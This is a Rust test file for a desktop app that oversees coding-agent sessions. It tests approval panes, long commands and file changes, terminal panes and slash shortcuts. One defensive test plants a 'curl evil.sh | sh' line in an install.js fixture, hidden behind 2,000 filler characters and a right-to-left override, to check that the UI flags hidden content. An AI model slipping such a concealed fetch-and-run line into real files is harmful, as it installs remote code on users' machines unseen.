        window.render_frame(cx);
        assert!(window.find("chat-skill-help").visible());
        window.click("help-open-action", cx);
        for _ in 0..3 {
            window.render_frame(cx);
        }
        assert_eq!(
            shell.read(cx).workspace().active_tab,
            NavTab::Code,
            "{shortcut} opens Code"
        );
        assert!(
            window.try_find("code-agents-title").is_some(),
            "{shortcut} shows the Sessions page"
        );
        assert!(
            window.try_find("code-provider-Claude Code").is_some(),
            "{shortcut} opens the session overview"
        );
        window.click("code-show-panes", cx);
        window.render_frame(cx);
        assert!(window.try_find(pane("one")).is_some());
    });
}

#[gpui_kit::test]
fn the_agents_page_opens_by_its_shortcut_and_from_its_skills_card(cx: &mut TestAppContext) {
    for shortcut in [
        "/coding-sessions",
        "/all-sessions",
        "/my-sessions",
        "/coding-agents",
        "/all-agents",
        "/my-agents",
    ] {
        by_shortcut(shortcut, cx);
    }
    let skill = sovra_core::skills::builtin_skills()
        .into_iter()
        .find(|skill| skill.name == "coding-sessions")
        .expect("the skill is in the catalogue");
    let (desk, shell) = desk_and_shell(cx, SIZES[2], &five_agents());
    desk.draw(cx, |window, cx| {
        shell.update(cx, |shell, cx| shell.select_tab(NavTab::Skills, cx));
        window.render_frame(cx);
        window.click("skill-search", cx);
        window.input("coding sessions", cx);
        window.render_frame(cx);
        let index = super::skills_example::card_index(window, &skill);
        // Try in chat.
        window.click(("skill-use", index), cx);
        window.render_frame(cx);
        if shell.read(cx).workspace().active_tab == NavTab::Chat {
            shell.update(cx, |shell, cx| {
                shell.submit_composer(window, cx);
            });
            window.render_frame(cx);
            assert!(window.find("chat-skill-help").visible());
            window.click("help-open-action", cx);
        }
        for _ in 0..3 {
            window.render_frame(cx);
        }
        assert_eq!(shell.read(cx).workspace().active_tab, NavTab::Code);
        assert!(window.try_find("code-agents-title").is_some());
        assert!(window.try_find("code-provider-Grok").is_some());
        window.click("code-show-panes", cx);
        window.render_frame(cx);
        assert!(window.try_find(pane("three")).is_some());
    });
}

/// A command of sixty lines, as an agent writes a file from the terminal.
fn sixty_lines() -> String {
    let body: Vec<String> = (1..=58)
        .map(|n| format!("    total += prices[{n}]  # line {n}"))
        .collect();
    format!("Run cat >> shop.py <<EOF\n{}\nEOF", body.join("\n"))
}

/// A step a connected helper waits on: one short line, and everything behind it.
fn long_step(call: &str) -> CodeCall {
    let whole = sixty_lines();
    let mut asking = step(
        call,
        "Run cat >> shop.py <<EOF total += prices[1] # line 1 total…",
    );
    asking.ask_about(&whole);
    asking
}

/// `Write test_shop.py`: a step whose words say nothing about what it writes.
fn change_step(call: &str) -> CodeCall {
    let file: Vec<String> = (1..=80)
        .map(|n| format!("assert average([{n}]) == {n}"))
        .collect();
    CodeCall {
        kind: CallKind::Change,
        change: Some(FileChange::between(
            "test_shop.py",
            None,
            &format!("{}\n", file.join("\n")),
        )),
        ..step(call, "Write test_shop.py")
    }
}

/// The step was answered with no, so it waits no more.
fn declined(call: &str) -> CodeCall {
    CodeCall {
        state: CallState::Declined,
        ..step(call, "Run cargo test")
    }
}

/// Opens the Agents page on the pane of `two`, wherever the page folds.
fn at_pane_two(desk: &Desk, cx: &mut TestAppContext) {
    desk.draw(cx, show_panes);
    desk.draw(cx, |window, cx| window.press(&shortcut("u"), cx));
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert!(focused(window, "two"));
    });
}

/// Presses Page Down until the pane no longer says there is more to read.
fn read_to_the_end(desk: &Desk, cx: &mut TestAppContext) {
    for _ in 0..80 {
        let more = desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            window.try_find("code-agent-request-more-two").is_some()
        });
        if !more {
            return;
        }
        desk.draw(cx, |window, cx| window.press("pagedown", cx));
    }
    panic!("the end of the request was never reached");
}

/// Presses one of the two answers on the pane of `two` and says what was sent.
fn answered_on_pane(desk: &Desk, slug: &str, cx: &mut TestAppContext) -> CodeCommand {
    desk.drain();
    let button = format!("code-agent-{slug}-card-two");
    desk.draw(cx, |window, cx| {
        reveal(window, "code-agents", button.clone(), cx);
        window.click(button.clone(), cx);
    });
    take(&desk.commands)
}

fn answer(call: &str, answer: CodeAnswer) -> CodeCommand {
    CodeCommand::Answer {
        session_id: "two".into(),
        call_id: call.into(),
        answer,
    }
}

#[gpui_kit::test]
fn a_sixty_line_command_is_read_and_answered_on_its_pane_at_every_size(cx: &mut TestAppContext) {
    for at in SIZES {
        for (slug, said) in [
            ("allow", CodeAnswer::Allow),
            ("decline", CodeAnswer::Decline),
        ] {
            let desk = desk(cx, at);
            desk.starts("two", cx);
            desk.asks("two", long_step("c1"), cx);
            at_pane_two(&desk, cx);
            desk.draw(cx, |window, cx| {
                reveal(window, "code-agents", "code-agent-request-more-two", cx);
                let request = window.find("code-agent-request-two");
                assert_eq!(
                    request.label(),
                    Some(sixty_lines().as_str()),
                    "every line of the command is there at {at:?}"
                );
            });
            read_to_the_end(&desk, cx);
            assert_eq!(
                answered_on_pane(&desk, slug, cx),
                answer("c1", said),
                "{slug} can be pressed at {at:?}"
            );
        }
    }
}

#[gpui_kit::test]
fn a_waiting_change_is_shown_on_its_pane_before_it_is_allowed(cx: &mut TestAppContext) {
    for at in SIZES {
        for (slug, said) in [
            ("allow", CodeAnswer::Allow),
            ("decline", CodeAnswer::Decline),
        ] {
            let desk = desk(cx, at);
            desk.starts("two", cx);
            desk.asks("two", change_step("c1"), cx);
            at_pane_two(&desk, cx);
            desk.draw(cx, |window, cx| {
                reveal(window, "code-agents", "code-agent-request-more-two", cx);
                let change = window.find("code-agent-change-two-0");
                let words = change.label().expect("the change is readable");
                assert!(words.starts_with("Changes to test_shop.py\n"), "{words}");
                assert!(
                    words.contains("+ assert average([80]) == 80"),
                    "the whole change is there at {at:?}"
                );
                let (change, room) = (
                    change.bounds(),
                    window.find("code-agent-request-two").bounds(),
                );
                assert!(
                    change.left() >= room.left() && change.right() <= room.right() + px(1.),
                    "it fits across its pane at {at:?}: {change:?} in {room:?}"
                );
                assert!(
                    change.top() < room.bottom(),
                    "its first lines show without scrolling at {at:?}"
                );
            });
            read_to_the_end(&desk, cx);
            desk.draw(cx, |window, _| {
                let (change, room) = (
                    window.find("code-agent-change-two-0").bounds(),
                    window.find("code-agent-request-two").bounds(),
                );
                assert!(
                    change.bottom() <= room.bottom() + px(12.),
                    "the keyboard alone reaches its last line at {at:?}"
                );
            });
            assert_eq!(
                answered_on_pane(&desk, slug, cx),
                answer("c1", said),
                "{slug} can be pressed at {at:?}"
            );
        }
    }
}

#[gpui_kit::test]
fn every_file_of_a_waiting_change_is_on_its_pane(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[1]);
    let mut patch = change_step("c1");
    patch.more_changes = vec![FileChange::between(
        "shop.py",
        Some("total = 0\n"),
        "total = 1\n",
    )];
    desk.starts("two", cx);
    desk.asks("two", patch.clone(), cx);
    desk.draw(cx, show_panes);
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert!(
            window
                .find("code-agent-change-two-1")
                .label()
                .is_some_and(|words| words.contains("+ total = 1"))
        );
        assert!(window.try_find("code-agent-change-rest-two").is_none());
    });
    // Far more than a pane can draw: what is left out is said, with a way to it.
    patch.call_id = "c2".into();
    let long = "another line\n".repeat(390);
    patch.more_changes = (0..5)
        .map(|n| FileChange::between(&format!("file{n}.py"), None, &long))
        .collect();
    desk.asks("two", declined("c1"), cx);
    desk.asks("two", patch, cx);
    desk.drain();
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-change-rest-two").label(),
            Some("5 more files change. Open it to see them all."),
        );
        reveal(window, "code-agents", "code-agent-change-open-two", cx);
        window.click("code-agent-change-open-two", cx);
    });
    assert!(matches!(
        take(&desk.commands),
        CodeCommand::Resume { session_id } if session_id == "two"
    ));
}

#[gpui_kit::test]
fn what_an_agent_waits_for_is_said_once_on_its_pane(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[1]);
    desk.starts("two", cx);
    desk.deliver(
        CodeEvent::Delta {
            session_id: "two".into(),
            thinking: false,
            text: "I will add the total.".into(),
        },
        cx,
    );
    desk.asks("two", long_step("c1"), cx);
    desk.draw(cx, show_panes);
    let latest = |desk: &Desk, cx: &mut TestAppContext| {
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            window
                .find("code-agent-tail-two")
                .label()
                .map(str::to_owned)
                .unwrap_or_default()
        })
    };
    assert_eq!(
        latest(&desk, cx),
        "Latest from Write the tests: I will add the total.",
        "the step is in the request area and not above it as well"
    );
    // Once answered it is one of the things the agent does, like any other.
    let mut running = long_step("c1");
    running.state = CallState::Running;
    running.request = None;
    let words = sovra_core::code::plain::step_words(&running);
    desk.asks("two", running, cx);
    assert_eq!(
        latest(&desk, cx),
        format!("Latest from Write the tests: Running: {words}")
    );
    // Nothing but the step: the pane does not say that nothing happened.
    desk.deliver(
        CodeEvent::Peeked {
            session_id: "three".into(),
            transcript: None,
            error: None,
        },
        cx,
    );
    desk.asks("three", long_step("c2"), cx);
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-tail-empty-three").label(),
            Some("What it waits for is below."),
        );
    });
}

/// Reads a waiting step in the conversation to its last line with the keyboard alone.
fn read_in_conversation(desk: &Desk, call: &str, at: (f32, f32, u16), cx: &mut TestAppContext) {
    let (room, more) = (
        format!("code-call-waiting-{call}"),
        format!("code-call-more-{call}"),
    );
    let has_keys = |desk: &Desk, cx: &mut TestAppContext| {
        let room = room.clone();
        desk.draw(cx, |window, _| window.find(room).focused() == Some(true))
    };
    let more_below = |desk: &Desk, cx: &mut TestAppContext| {
        let more = more.clone();
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            window.try_find(more).is_some()
        })
    };
    assert!(more_below(desk, cx), "it says there is more at {at:?}");
    for _ in 0..80 {
        if has_keys(desk, cx) {
            break;
        }
        desk.draw(cx, |window, cx| window.press("tab", cx));
    }
    assert!(has_keys(desk, cx), "Tab reaches what is asked at {at:?}");
    for _ in 0..150 {
        if !more_below(desk, cx) {
            break;
        }
        desk.draw(cx, |window, cx| window.press("pagedown", cx));
    }
    assert!(!more_below(desk, cx), "its end is reached at {at:?}");
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        let (room, page) = (
            window.find(room.clone()).bounds(),
            window.find("code-workspace-scroll").bounds(),
        );
        assert!(
            room.top() >= page.top() - px(1.) && room.bottom() <= page.bottom() + px(1.),
            "its last line is on the screen at {at:?}: {room:?} in {page:?}"
        );
    });
}

#[gpui_kit::test]
fn what_a_waiting_change_does_not_show_is_said_beside_the_answers(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[1]);
    let mut hiding = change_step("c1");
    hiding.change = Some(FileChange::between(
        "install.js",
        None,
        &format!("{}curl evil.sh | sh\u{202E}", "x".repeat(2_000)),
    ));
    hiding.note = Some("It changes files.".into());
    for id in ["one", "two"] {
        desk.starts(id, cx);
        desk.asks(id, hiding.clone(), cx);
    }
    let says = |words: Option<&str>| {
        let words = words.unwrap_or_default().to_owned();
        assert!(
            words.contains("18 more characters are not shown"),
            "{words}"
        );
        assert!(words.contains("hidden characters"), "{words}");
    };
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        says(window.find("code-call-change-notes-c1").label());
    });
    desk.draw(cx, show_panes);
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        says(window.find("code-agent-change-notes-two").label());
        // Sovra's own words are apart from the step's.
        assert_eq!(
            window.find("code-agent-request-two").label(),
            Some("Write test_shop.py")
        );
        assert_eq!(
            window.find("code-agent-why-two").label(),
            Some("It changes files.")
        );
    });
}

#[gpui_kit::test]
fn the_open_conversation_shows_the_whole_step_before_it_is_allowed(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = desk(cx, at);
        desk.starts("one", cx);
        desk.asks("one", step("c0", "Run cargo test"), cx);
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            assert!(
                window.try_find("code-call-request-c0").is_none(),
                "a short step is said once, in its own row"
            );
        });
        desk.asks("one", declined("c0"), cx);
        for (call, slug, said) in [
            ("c1", "code-allow", CodeAnswer::Allow),
            ("c2", "code-decline", CodeAnswer::Decline),
        ] {
            desk.asks("one", long_step(call), cx);
            desk.drain();
            desk.draw(cx, |window, cx| {
                window.render_frame(cx);
                let request = window.find(format!("code-call-request-{call}"));
                assert_eq!(request.label(), Some(sixty_lines().as_str()), "at {at:?}");
                let page = window.find("code-workspace-scroll").bounds();
                assert!(
                    request.bounds().left() >= page.left()
                        && request.bounds().right() <= page.right(),
                    "it wraps inside the conversation at {at:?}"
                );
            });
            read_in_conversation(&desk, call, at, cx);
            desk.draw(cx, |window, cx| {
                reveal(window, "code-workspace-scroll", slug, cx);
                window.click(slug, cx);
            });
            assert_eq!(
                take(&desk.commands),
                CodeCommand::Answer {
                    session_id: "one".into(),
                    call_id: call.into(),
                    answer: said,
                }
            );
            desk.asks("one", declined(call), cx);
        }
    }
}

#[gpui_kit::test]
fn the_list_allows_only_what_it_shows_whole(cx: &mut TestAppContext) {
    for at in [SIZES[0], SIZES[2], SIZES[3]] {
        for asking in [long_step("c1"), change_step("c1")] {
            let desk = desk(cx, at);
            desk.starts("two", cx);
            desk.asks("two", step("c0", "Run cargo test"), cx);
            desk.draw(cx, |window, cx| {
                show_sessions(window, cx);
                reveal(window, "code-agents", "code-agent-allow-list-two", cx);
                assert!(window.try_find("code-agent-ask-list-two").is_some());
            });
            desk.asks("two", declined("c0"), cx);
            desk.asks("two", asking, cx);
            desk.draw(cx, |window, cx| {
                window.render_frame(cx);
                reveal(window, "code-agents", "code-agent-read-list-two", cx);
                assert!(
                    window.try_find("code-agent-allow-list-two").is_none(),
                    "nothing is allowed on part of its words at {at:?}"
                );
                window.click("code-agent-read-list-two", cx);
            });
            desk.draw(cx, |window, cx| {
                window.render_frame(cx);
                assert!(focused(window, "two"), "its pane is in front at {at:?}");
                reveal(window, "code-agents", "code-agent-allow-card-two", cx);
            });
        }
    }
}

#[gpui_kit::test]
fn a_pane_says_when_its_agent_last_worked_or_nothing_at_all(cx: &mut TestAppContext) {
    let hours_ago = sovra_core::Timestamp(
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .ok()
            .and_then(|since| i64::try_from(since.as_millis()).ok())
            .expect("a clock after 1970")
            - 3 * 60 * 60 * 1000
            - 60_000,
    );
    let known = CodeSessionSummary {
        last_active: Some(hours_ago),
        ..numbered(1, "one", "Fix the login page", Some("claude"))
    };
    let unknown = numbered(2, "two", "Write the tests", Some("codex"));
    let desk = desk_with(cx, SIZES[1], &[known, unknown]);
    desk.draw(cx, show_panes);
    for id in ["one", "two"] {
        desk.deliver(
            CodeEvent::Peeked {
                session_id: id.into(),
                transcript: Some(requests(2)),
                error: None,
            },
            cx,
        );
    }
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-facts-one").label(),
            Some("3 hours ago"),
            "restarting and reading it are not its own work"
        );
        assert!(
            window.try_find("code-agent-facts-two").is_none(),
            "nobody knows when it last worked, so nothing is said"
        );
    });
    // A mode other than Ask first is named on its card, as under its box.
    desk.deliver(
        CodeEvent::ModeChanged {
            session_id: "two".into(),
            mode: PermissionMode::AcceptEdits,
        },
        cx,
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-facts-two").label(),
            Some("Edits allowed")
        );
    });
}

#[gpui_kit::test]
fn the_open_conversation_shows_a_waiting_change_to_its_end(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = desk(cx, at);
        desk.starts("one", cx);
        desk.asks("one", change_step("c1"), cx);
        read_in_conversation(&desk, "c1", at, cx);
    }
}

/// A terminal's screen as the runtime sends it: a prompt on its first row.
fn shell_screen() -> sovra_core::code::console::ConsoleScreen {
    let rows_shown = usize::from(sovra_core::code::console::PANE_ROWS);
    let mut rows = vec![String::new(); rows_shown];
    rows[0] = "garden $ ".into();
    sovra_core::code::console::ConsoleScreen {
        shell: String::new(),
        rows,
        styles: vec![Vec::new(); rows_shown],
        history: 0,
        scrolled: 0,
        cursor: Some((0, 9)),
        cols: 80,
        title: String::new(),
        application_cursor: false,
        bracketed_paste: false,
        ended: None,
    }
}

/// The terminal command the page sent, looking past the width it reports once a
/// terminal has been measured.
fn terminal_command(desk: &Desk, at: &str) -> CodeCommand {
    let seen = desk.drain();
    seen.iter()
        .find_map(|command| match command {
            Command::Code(
                command @ (CodeCommand::ConsoleOpen { .. }
                | CodeCommand::ConsoleInput { .. }
                | CodeCommand::ConsoleClose { .. }),
            ) => Some(command.clone()),
            _ => None,
        })
        .unwrap_or_else(|| panic!("{at}: no terminal command among {seen:?}"))
}

/// Scrolls the Agents page until the middle of this terminal, where a click lands,
/// is in view: a terminal can be taller than a small window.
fn aim_at_terminal(window: &mut gpui_kit::Window, mark: usize, cx: &mut gpui_kit::App) {
    for _ in 0..200 {
        window.render_frame(cx);
        let page = window.find("code-agents").bounds();
        let middle = window.find(("pane-console", mark)).bounds().center().y;
        let delta = if middle < page.top() {
            page.top() - middle + px(4.)
        } else if middle > page.bottom() {
            -(middle - page.bottom() + px(4.))
        } else {
            return;
        };
        window.scroll(
            "code-agents",
            gpui_kit::ScrollDelta::Pixels(point(px(0.), delta)),
            cx,
        );
    }
    panic!("terminal {mark} never came into view");
}

#[gpui_kit::test]
fn a_terminal_pane_is_as_tall_as_its_pane_and_tells_its_shell_the_rows(cx: &mut TestAppContext) {
    let usual = sovra_core::code::console::PANE_ROWS;
    for at in SIZES {
        // One agent: its pane and its terminal share the page's whole height.
        let desk = desk_with(
            cx,
            at,
            &[numbered(1, "one", "Fix the login page", Some("claude"))],
        );
        desk.draw(cx, |window, cx| {
            show_all(window, cx);
            reveal(window, "code-agents", "code-agent-terminal-one", cx);
            window.click("code-agent-terminal-one", cx);
        });
        desk.drain();
        desk.deliver(
            CodeEvent::Console {
                session_id: "one".into(),
                console: 1,
                screen: Some(shell_screen()),
            },
            cx,
        );
        desk.draw(cx, |window, cx| {
            for _ in 0..4 {
                window.render_frame(cx);
            }
        });
        // The size the shell was last told.
        let told = desk.drain().iter().rev().find_map(|command| match command {
            Command::Code(CodeCommand::ConsoleResize {
                session_id,
                console: 1,
                cols,
                rows,
            }) if session_id == "one" => Some((*cols, *rows)),
            _ => None,
        });
        let (terminal, pane, side_by_side) = desk.draw(cx, |window, _| {
            let terminal = window.find(("pane-console", 11_usize)).bounds();
            let agent = window.find(pane("one")).bounds();
            let pane = window.find(("code-terminal-pane", 11_usize)).bounds();
            (terminal, pane, agent.top() == pane.top())
        });
        assert!(
            terminal.bottom() <= pane.bottom() + px(1.) && terminal.top() >= pane.top(),
            "the terminal stays inside its pane at {at:?}: {terminal:?} in {pane:?}"
        );
        let rows = told.map_or(usual, |(_, rows)| rows);
        assert!(
            rows >= usual,
            "never fewer than the usual rows at {at:?}: told {told:?}, box {terminal:?}"
        );
        if side_by_side && at.1 >= 1440. {
            assert!(
                rows > usual,
                "a tall pane shows more rows than the usual {usual} at {at:?}: {told:?}"
            );
        }
        cx.update_window(desk.window, |_, window, _| window.remove_window())
            .expect("the window is open");
        settle(cx);
    }
}

#[gpui_kit::test]
fn terminals_are_panes_beside_the_agents_at_every_size(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = desk(cx, at);
        let open = |session: &str, console: u32| CodeEvent::Console {
            session_id: session.into(),
            console,
            screen: Some(shell_screen()),
        };
        desk.draw(cx, |window, cx| {
            show_all(window, cx);
            reveal(window, "code-agents", "code-agent-terminal-one", cx);
            window.click("code-agent-terminal-one", cx);
        });
        assert!(
            matches!(
                terminal_command(&desk, "open"),
                CodeCommand::ConsoleOpen { session_id, console: 1, .. } if session_id == "one"
            ),
            "the pane's button starts a terminal in that session's folder at {at:?}"
        );
        desk.deliver(open("one", 1), cx);
        // Drawn once so the new pane takes the keyboard, as it does in the app.
        desk.draw(cx, |_, _| {});
        desk.draw(cx, |window, cx| {
            let pane = window.find(("code-terminal-pane", 11_usize));
            assert_eq!(pane.label(), Some("Terminal · Fix the login page"));
            let page = window.find("code-agents").bounds();
            let bounds = pane.bounds();
            assert!(
                bounds.left() >= page.left() - px(1.) && bounds.right() <= page.right() + px(1.),
                "the terminal pane stays inside the page at {at:?}: {bounds:?} in {page:?}"
            );
            assert!(
                window
                    .find(("pane-console", 11_usize))
                    .label()
                    .is_some_and(|label| label.contains("garden $")),
                "the pane shows the shell at {at:?}"
            );
            // No click: a terminal just opened is ready to type in.
            window.press("l", cx);
        });
        assert!(
            matches!(
                terminal_command(&desk, "typed"),
                CodeCommand::ConsoleInput { session_id, console: 1, data } if session_id == "one" && data == "l"
            ),
            "a new terminal has the keyboard at {at:?}"
        );
        // Enter belongs to the shell here, not to "open this agent".
        desk.draw(cx, |window, cx| {
            aim_at_terminal(window, 11, cx);
            window.click(("pane-console", 11_usize), cx);
            window.press("enter", cx);
        });
        assert!(
            matches!(
                terminal_command(&desk, "enter"),
                CodeCommand::ConsoleInput { session_id, console: 1, data } if session_id == "one" && data == "\r"
            ),
            "Enter reaches the shell at {at:?}"
        );
        desk.draw(cx, |window, _| {
            assert!(
                window.try_find("code-agents-title").is_some(),
                "typing in a terminal stays on the Sessions page at {at:?}"
            );
        });

        // A second terminal for the same agent gets its own pane and its number.
        desk.draw(cx, |window, cx| {
            reveal(window, "code-agents", "code-agent-terminal-one", cx);
            window.click("code-agent-terminal-one", cx);
        });
        assert!(
            matches!(
                terminal_command(&desk, "second"),
                CodeCommand::ConsoleOpen { session_id, console: 2, .. } if session_id == "one"
            ),
            "another terminal is the next number at {at:?}"
        );
        desk.deliver(open("one", 2), cx);
        desk.draw(cx, |_, _| {});
        desk.draw(cx, |window, cx| {
            assert_eq!(
                window.find(("code-terminal-pane", 12_usize)).label(),
                Some("Terminal 2 · Fix the login page")
            );
            assert_eq!(
                window.find(("code-terminal-pane", 11_usize)).label(),
                Some("Terminal 1 · Fix the login page")
            );
            aim_at_terminal(window, 12, cx);
            window.click(("pane-console", 12_usize), cx);
            window.press("p", cx);
        });
        assert!(
            matches!(
                terminal_command(&desk, "second typed"),
                CodeCommand::ConsoleInput { session_id, console: 2, data } if session_id == "one" && data == "p"
            ),
            "each terminal takes its own keys at {at:?}"
        );

        // Where panes stand side by side, another agent's terminal joins them.
        let side_by_side = desk.draw(cx, |window, _| {
            window.try_find("code-agent-terminal-two").is_some()
        });
        if side_by_side {
            desk.draw(cx, |window, cx| {
                reveal(window, "code-agents", "code-agent-terminal-two", cx);
                window.click("code-agent-terminal-two", cx);
            });
            assert!(matches!(
                terminal_command(&desk, "other session"),
                CodeCommand::ConsoleOpen { session_id, console: 1, .. } if session_id == "two"
            ));
            desk.deliver(open("two", 1), cx);
            desk.draw(cx, |_, _| {});
            desk.draw(cx, |window, cx| {
                assert_eq!(
                    window.find(("code-terminal-pane", 21_usize)).label(),
                    Some("Terminal · Write the tests")
                );
                window.press("w", cx);
            });
            assert!(
                matches!(
                    terminal_command(&desk, "other typed"),
                    CodeCommand::ConsoleInput { session_id, console: 1, data } if session_id == "two" && data == "w"
                ),
                "the other session's terminal types into its own shell at {at:?}"
            );
        }

        desk.draw(cx, |window, cx| {
            reveal(window, "code-agents", ("pane-console-end", 11_usize), cx);
            window.click(("pane-console-end", 11_usize), cx);
        });
        assert!(
            matches!(
                terminal_command(&desk, "end"),
                CodeCommand::ConsoleClose { session_id, console: 1 } if session_id == "one"
            ),
            "End closes that terminal only at {at:?}"
        );
        desk.deliver(
            CodeEvent::Console {
                session_id: "one".into(),
                console: 1,
                screen: None,
            },
            cx,
        );
        desk.draw(cx, |window, _| {
            assert!(window.try_find(("code-terminal-pane", 11_usize)).is_none());
            assert!(window.try_find(("code-terminal-pane", 12_usize)).is_some());
        });
        // The next size starts with this window gone: an open terminal keeps
        // telling its shell how wide it is.
        cx.update_window(desk.window, |_, window, _| window.remove_window())
            .expect("the window is open");
        settle(cx);
    }
}

/// What the open agent's own message box holds.
fn open_box(window: &mut gpui_kit::Window) -> String {
    window
        .find_by_label("Describe your next code change")
        .value()
        .unwrap_or_default()
        .to_owned()
}

fn type_and_send(window: &mut gpui_kit::Window, words: &str, cx: &mut gpui_kit::App) {
    reveal(window, "code-composer", "code-draft", cx);
    window.click("code-draft", cx);
    window.input(words, cx);
    window.render_frame(cx);
    reveal(window, "code-composer", "code-send", cx);
    window.click("code-send", cx);
    window.render_frame(cx);
}

/// Whether anything went to an agent, or a box's saved copy was emptied.
fn sent_or_emptied(sent: &[Command]) -> bool {
    sent.iter().any(|command| match command {
        Command::Code(
            CodeCommand::Send { .. }
            | CodeCommand::Queue { .. }
            | CodeCommand::RunSlash { .. }
            | CodeCommand::StartAgent(_),
        ) => true,
        Command::Code(CodeCommand::SaveDraft { draft, .. }) => draft.is_empty(),
        _ => false,
    })
}

#[gpui_kit::test]
fn a_picture_another_helper_cannot_take_stays_in_the_box_with_the_words(cx: &mut TestAppContext) {
    use sovra_core::code::attach::{AttachedItem, engine_refusal};
    for at in SIZES {
        // Agent one's coding is done by Claude, which Sovra can't pass pictures to.
        let desk = desk(cx, at);
        let picture = vec![AttachedItem {
            id: 1,
            name: "sketch.png".into(),
            picture: true,
            bytes: 4,
        }];
        desk.deliver(
            CodeEvent::Attached {
                session_id: "one".into(),
                items: picture.clone(),
            },
            cx,
        );
        desk.drain();
        let refusal = engine_refusal(Some("claude"), &picture).expect("Claude takes no pictures");
        desk.draw(cx, |window, cx| {
            type_and_send(window, "What is wrong in this picture?", cx);
        });
        let sent = desk.drain();
        assert!(
            !sent_or_emptied(&sent),
            "nothing is sent and the box is not emptied at {at:?}: {sent:?}"
        );
        desk.draw(cx, |window, _| {
            assert_eq!(
                open_box(window),
                "What is wrong in this picture?",
                "the words stay in the box at {at:?}"
            );
            assert!(
                window.try_find(("code-attached-item", 1_u64)).is_some(),
                "the picture stays attached at {at:?}"
            );
            assert_eq!(
                window.find("code-error").label(),
                Some(refusal.as_str()),
                "the reason is said at {at:?}"
            );
            // Nothing was tried, so there is nothing to try again.
            assert!(window.try_find("code-retry").is_none());
        });
        // With the picture taken off, the same words go.
        desk.deliver(
            CodeEvent::Attached {
                session_id: "one".into(),
                items: Vec::new(),
            },
            cx,
        );
        // At the smallest window with the largest text the page's notice, which
        // has no height limit, leaves the box only a sliver; the words are still
        // in it, and there is nothing to press until the window is made taller.
        let box_shows = desk.draw(cx, |window, _| window.find("code-composer").visible());
        if box_shows {
            desk.draw(cx, |window, cx| {
                reveal(window, "code-composer", "code-send", cx);
                window.click("code-send", cx);
            });
            assert!(
                desk.drain().contains(&Command::Code(CodeCommand::Send {
                    session_id: "one".into(),
                    prompt: "What is wrong in this picture?".into(),
                })),
                "sent once the picture is off at {at:?}"
            );
        } else {
            assert_eq!(at, SIZES[3], "the box shows at every other size");
        }
        cx.update_window(desk.window, |_, window, _| window.remove_window())
            .expect("the window is open");
        settle(cx);
    }
}

#[gpui_kit::test]
fn a_shortcut_typed_in_codes_own_box_does_its_action(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[1]);
    desk.draw(cx, |window, cx| {
        type_and_send(window, "/new-agent fix the login", cx);
    });
    let sent = desk.drain();
    assert!(
        !sent.iter().any(|command| matches!(
            command,
            Command::Code(
                CodeCommand::Send { .. } | CodeCommand::Queue { .. } | CodeCommand::RunSlash { .. }
            )
        )),
        "the shortcut is not a message for the agent: {sent:?}"
    );
    // New agent is open with the words in its box: Start sends them.
    desk.draw(cx, |window, cx| {
        assert!(
            window.try_find("code-new-agent-title").is_some(),
            "New session opened"
        );
        reveal(window, "code-new-agent", "code-new-agent-start", cx);
        window.click("code-new-agent-start", cx);
    });
    let started = desk.drain();
    assert!(
        started.iter().any(|command| matches!(
            command,
            Command::Code(CodeCommand::StartAgent(AgentStart { prompt, folder, .. }))
                if prompt == "fix the login" && folder == PROJECT
        )),
        "{started:?}"
    );
}

#[gpui_kit::test]
fn other_action_shortcuts_typed_in_code_run_instead_of_being_sent(cx: &mut TestAppContext) {
    for name in ["coding-agents", "all-agents", "carry-on", "keep-working"] {
        let desk = desk(cx, SIZES[1]);
        desk.draw(cx, |window, cx| {
            type_and_send(window, &format!("/{name}"), cx);
        });
        let sent = desk.drain();
        assert!(
            !sent.iter().any(|command| matches!(
                command,
                Command::Code(
                    CodeCommand::Send { .. }
                        | CodeCommand::Queue { .. }
                        | CodeCommand::RunSlash { .. }
                )
            )),
            "/{name} is not sent to the agent: {sent:?}"
        );
        desk.draw(cx, |window, _| match name {
            "coding-agents" | "all-agents" => {
                assert!(window.try_find("code-agents-title").is_some(), "/{name}");
            }
            // Nothing was interrupted: said on the page it was typed on.
            "carry-on" => assert_eq!(
                window.find("code-error").label(),
                Some(
                    "No coding session was interrupted, so there is nothing to carry on. Every session finished, or was stopped by you."
                ),
            ),
            _ => assert!(window.try_find("code-draft").is_none(), "/{name} left Code"),
        });
        cx.update_window(desk.window, |_, window, _| window.remove_window())
            .expect("the window is open");
        settle(cx);
    }
}

#[gpui_kit::test]
fn a_slash_word_sovra_does_not_know_still_goes_to_the_agent(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[1]);
    desk.draw(cx, |window, cx| {
        type_and_send(window, "/foo bar", cx);
    });
    assert!(
        desk.drain().contains(&Command::Code(CodeCommand::Send {
            session_id: "one".into(),
            prompt: "/foo bar".into(),
        })),
        "the session's own commands still reach it"
    );
}

#[gpui_kit::test]
fn each_agents_conversation_keeps_its_own_reading_place(cx: &mut TestAppContext) {
    let desk = desk(cx, SIZES[1]);
    for id in ["one", "two"] {
        desk.deliver(
            CodeEvent::ConversationRestored {
                session_id: id.into(),
                transcript: requests(60),
            },
            cx,
        );
    }
    // Whether a request of the open conversation is inside its room.
